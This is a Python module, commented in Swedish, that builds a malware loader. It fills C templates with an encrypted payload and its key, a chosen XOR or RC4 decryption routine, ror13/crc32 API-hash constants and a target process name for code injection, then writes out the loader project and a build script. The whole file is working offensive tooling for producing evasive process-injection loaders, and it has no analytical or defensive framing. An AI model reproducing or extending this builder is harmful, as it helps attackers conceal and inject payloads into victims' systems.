"""builder: läser templates, substituerar placeholders, skriver ut projektet.

Placeholders i templates:

  {{PAYLOAD_BYTES}}      hex-lista (16 värden per rad) av krypterade bytes
  {{PAYLOAD_LEN}}        payloadlängd i bytes
  {{KEY_BYTES}}          hex-lista av nyckelbytes
  {{KEY_LEN}}            nyckellängd i bytes
  {{CIPHER_DECRYPT_FN}}  namnet på vald C-dekrypteringsrutin (DecryptXor/DecryptRc4)
  {{CIPHER_NAME}}        läsbart chiffernamn (rolling-XOR/RC4)
  {{HASH_DEFINES}}       #define-block med hash-konstanter (från hasher.py)
  {{HASH_IMPL}}          vald C-hash-implementation (ror13/crc32-block)
  {{CRYPTO_IMPL}}        vald C-dekrypteringsimplementation (xor/rc4-block)
  {{TARGET_PROCESS}}     target-processens namn (inbäddat i main.c)

Impl-block i api.c.tmpl/crypto.c.tmpl markeras med sentinel-rader:

  // >>> IMPL:<namn>
  ...kod...
  // <<< IMPL:<namn>

Builder strippar alla block och sätter in exakt det valda vid platshållaren —
ingen runtime-gren och ingen död kod i genererad C.
"""

import re
from pathlib import Path
from typing import Dict, List

from . import hasher

TEMPLATES_DIR = Path(__file__).parent / "templates"

CIPHER_NAME = {"xor": "rolling-XOR", "rc4": "RC4"}
CIPHER_FN = {"xor": "DecryptXor", "rc4": "DecryptRc4"}

# template -> relativ destinationsväg i --out-dir
TEMPLATE_FILES = {
    "main.c": "src/main.c",
    "api.c": "src/api.c",
    "api.h": "src/api.h",
    "payload.c": "src/payload.c",
    "payload.h": "src/payload.h",
    "crypto.c": "src/crypto.c",
    "crypto.h": "src/crypto.h",
    "inject.c": "src/inject.c",
    "inject.h": "src/inject.h",
    "mem.c": "src/mem.c",
    "mem.h": "src/mem.h",
    "build.bat": "build.bat",
}


def _format_byte_array(data: bytes, indent: str = "    ") -> str:
    """'0x2a, 0x27, ...' — 16 värden per rad, C-array-brödtext."""
    rows = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        rows.append(indent + ", ".join(f"0x{b:02x}" for b in chunk))
    return ",\n".join(rows)


def _extract_impl(text: str, marker: str) -> str:
    """Hämtar kodblocket mellan sentinel-raderna för <marker>."""
    pattern = re.compile(
        r"^[ \t]*// >>> IMPL:" + re.escape(marker) + r"[^\n]*\n(?P<body>.*?)"
        r"^[ \t]*// <<< IMPL:" + re.escape(marker) + r"[^\n]*\n?",
        re.MULTILINE | re.DOTALL,
    )
    match = pattern.search(text)
    if not match:
        raise ValueError(f"impl-block saknas i template: {marker!r}")
    return match.group("body").strip("\n")


def _strip_impls(text: str) -> str:
    """Tar bort alla sentinel-block (valt block sätts in via platshållaren)."""
    pattern = re.compile(
        r"^[ \t]*// >>> IMPL:\S+[^\n]*\n.*?^[ \t]*// <<< IMPL:\S+[^\n]*\n?",
        re.MULTILINE | re.DOTALL,
    )
    return pattern.sub("", text)


def build(payload: bytes, key: bytes, cipher: str, hash_alg: str,
          target: str, out_dir: Path) -> List[str]:
    """Genererar hela loader-projektet i out_dir; returnerar skrivna filer."""
    out_dir = Path(out_dir)

    if out_dir.exists() and any(out_dir.iterdir()):
        print(f"[!] varning: '{out_dir}' innehåller redan filer — "
              f"befintliga filer skrivs över")

    crypto_tmpl = (TEMPLATES_DIR / "crypto.c.tmpl").read_text(encoding="utf-8")
    api_tmpl = (TEMPLATES_DIR / "api.c.tmpl").read_text(encoding="utf-8")

    crypto_impl = _extract_impl(crypto_tmpl, cipher)
    hash_impl = _extract_impl(api_tmpl, hash_alg)

    substitutions: Dict[str, str] = {
        "{{PAYLOAD_BYTES}}": _format_byte_array(payload),
        "{{PAYLOAD_LEN}}": str(len(payload)),
        "{{KEY_BYTES}}": _format_byte_array(key),
        "{{KEY_LEN}}": str(len(key)),
        "{{CIPHER_DECRYPT_FN}}": CIPHER_FN[cipher],
        "{{CIPHER_NAME}}": CIPHER_NAME[cipher],
        "{{HASH_DEFINES}}": hasher.hash_defines(hash_alg),
        "{{TARGET_PROCESS}}": target,
    }

    written: List[str] = []
    for tmpl_name, rel_path in TEMPLATE_FILES.items():
        text = (TEMPLATES_DIR / f"{tmpl_name}.tmpl").read_text(encoding="utf-8")
        if tmpl_name == "api.c":
            text = _strip_impls(text).replace("{{HASH_IMPL}}", hash_impl)
        if tmpl_name == "crypto.c":
            text = _strip_impls(text).replace("{{CRYPTO_IMPL}}", crypto_impl)
        for placeholder, value in substitutions.items():
            text = text.replace(placeholder, value)

        dest = out_dir / rel_path
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_text(text, encoding="utf-8")
        written.append(str(dest))

    return written
